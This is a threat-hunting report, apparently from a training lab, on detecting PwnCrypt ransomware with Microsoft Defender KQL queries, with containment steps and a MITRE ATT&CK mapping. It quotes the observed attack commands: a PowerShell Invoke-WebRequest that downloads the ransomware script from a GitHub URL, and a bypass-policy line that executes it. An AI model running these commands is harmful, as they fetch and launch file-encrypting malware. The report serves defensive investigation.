# Threat Hunt Report: PwnCrypt Ransomware Investigation

---

# Technology Utilized
- Microsoft Defender for Endpoint | Endpoint Detection & Response (EDR) platform 
- Kusto Query Language (KQL) | Log Querying & Analytics
- Microsoft Azure Virtual Machines (VM)

# Cybersecurity Framework
- MITRE ATT&CK Framework | Mapping to relevant tactics, techniques, & procedures (TTPs)

---

## Pre-Threat Hunt Intelligence

### Threat Overview
- **Ransomware Family:** PwnCrypt
- **Execution Method:** PowerShell-based payload used to encrypt files on infected systems
- **Encryption Standard:** AES-256
- **Known Target Directory:** `C:\Users\Public\Desktop`
- **Behavior:** Encrypts files and prepends the `.pwncrypt` extension to filenames

**Example:**

```text
hello.txt → hello.pwncrypt.txt
```

### Known Indicators of Compromise (IOCs)

```text
*.pwncrypt.*
```

### Relevant Threat Hunt Tables
- `DeviceProcessEvents`
- `DeviceFileEvents`

---

## Phase 1: IOC Validation via DeviceFileEvents

The security team initiated the investigation by searching for the known indicator of compromise (IOC), `.pwncrypt`, within the `DeviceFileEvents` table.

### Query Used

```kusto
// Checks for file events matching the PwnCrypt IOC
let targetDevice = "windows-target-";

DeviceFileEvents
| where DeviceName == targetDevice
| where FileName contains ".pwncrypt"
| project Timestamp,
          ActionType,
          DeviceName,
          FileName,
          FolderPath,
          InitiatingProcessCommandLine
| order by Timestamp desc
```
> **Important Note:** Microsoft Defender truncates `DeviceName` values after 15 characters. Due to this limitation, the queries I used targeted `windows-target-` rather than the full hostname `windows-target-1`.

### Findings

The query results confirmed that `windows-target-1` had been impacted by the **PwnCrypt ransomware**.

Multiple encrypted files were identified, including:

```text
8876_EmployeeRecords.pwncrypt.csv
1706_ProjectList.pwncrypt.csv
8227_CompanyFinancials.pwncrypt.csv
```

The associated initiating process consistently showed suspicious PowerShell execution:

```powershell
powershell.exe -ExecutionPolicy Bypass -File C:\programdata\pwncrypt.ps1
```

A file creation event for `pwncrypt.ps1` was observed at the following timestamp:

```text
June 7, 2026 — 8:12:49 PM ET
```

This timestamp was used as the pivot point for additional investigation within the `DeviceProcessEvents` table.

---

## Phase 2: Process Analysis via DeviceProcessEvents

A second query was performed to identify process execution occurring near the time `pwncrypt.ps1` was created.

### Query Used

```kusto
// Check process logs surrounding pwncrypt.ps1 creation time
let targetDevice = "windows-target-";
let specificTime = datetime(2026-06-08T00:12:49.5965458Z);

DeviceProcessEvents
| where DeviceName == targetDevice
| where Timestamp between ((specificTime - 5m) .. (specificTime + 5m))
| project Timestamp,
          DeviceName,
          FileName,
          FolderPath,
          ProcessCommandLine,
          AccountName
| order by Timestamp desc
```

---

## Investigation Findings

### Initial Ransomware Staging Activity

Initial ransomware staging activity was identified on:

```text
June 7, 2026 — 8:12:47 PM ET
```

The following PowerShell command was executed:

```powershell
powershell.exe -ExecutionPolicy Bypass -Command Invoke-WebRequest `
-Uri https://raw.githubusercontent.com/joshmadakor/lognpacific-public/refs/heads/main/cyber-range/entropy-gorilla/pwncrypt.ps1 `
-OutFile C:\programdata\pwncrypt.ps1
```

This command used `Invoke-WebRequest` to download the malicious `pwncrypt.ps1` payload into:

```text
C:\ProgramData\
```

This activity marked the **beginning of the ransomware attack**, as the payload was successfully staged onto the host.

### Ransomware Execution

Approximately six seconds later, the ransomware payload was executed using the following command:

```powershell
powershell.exe -ExecutionPolicy Bypass -File C:\programdata\pwncrypt.ps1
```

This execution event initiated the ransomware encryption process responsible for renaming and encrypting files previously observed in the `DeviceFileEvents` table.

---

## Incident Response Actions

Following confirmation of ransomware activity, the investigation transitioned from threat hunting to immediate incident response.

The following containment and remediation actions were performed:

- The infected host, `windows-target-1`, was isolated to prevent lateral movement and additional payload retrieval using the Microsoft Defender XDR **"Isolate Device"** feature.
- Malicious PowerShell execution was terminated.
- The malicious file `pwncrypt.ps1` was removed from the host.
- Additional threat hunting was conducted across the environment to identify any further compromise. Results determined the infection was isolated to `windows-target-1`.
- Encrypted files were restored from known-good backups.

---

## MITRE ATT&CK TTP Mapping

### T1059.001 — PowerShell
**Explanation:**  
PowerShell executed `pwncrypt.ps1` using `ExecutionPolicy Bypass` to run ransomware.

### T1105 — Ingress Tool Transfer
**Explanation:**  
`Invoke-WebRequest` downloaded the PwnCrypt payload onto the infected system.

### T1486 — Data Encrypted for Impact
**Explanation:**  
Files were encrypted and renamed with the `.pwncrypt` extension.

---

## Incident Timeline

```text
8:12:47 PM — PwnCrypt payload downloaded to host
8:12:49 PM — pwncrypt.ps1 written to disk
8:12:53 PM — ransomware execution initiated
8:12:54 PM+ — file encryption activity observed
```

## Conclusion

Threat hunting activity successfully identified indicators of the **PwnCrypt ransomware** on `windows-target-1`. Analysis of `DeviceFileEvents` and `DeviceProcessEvents` confirmed the attack chain from initial payload download to ransomware execution. Prompt containment measures prevented lateral spread, and recovery operations successfully restored affected files from backups.
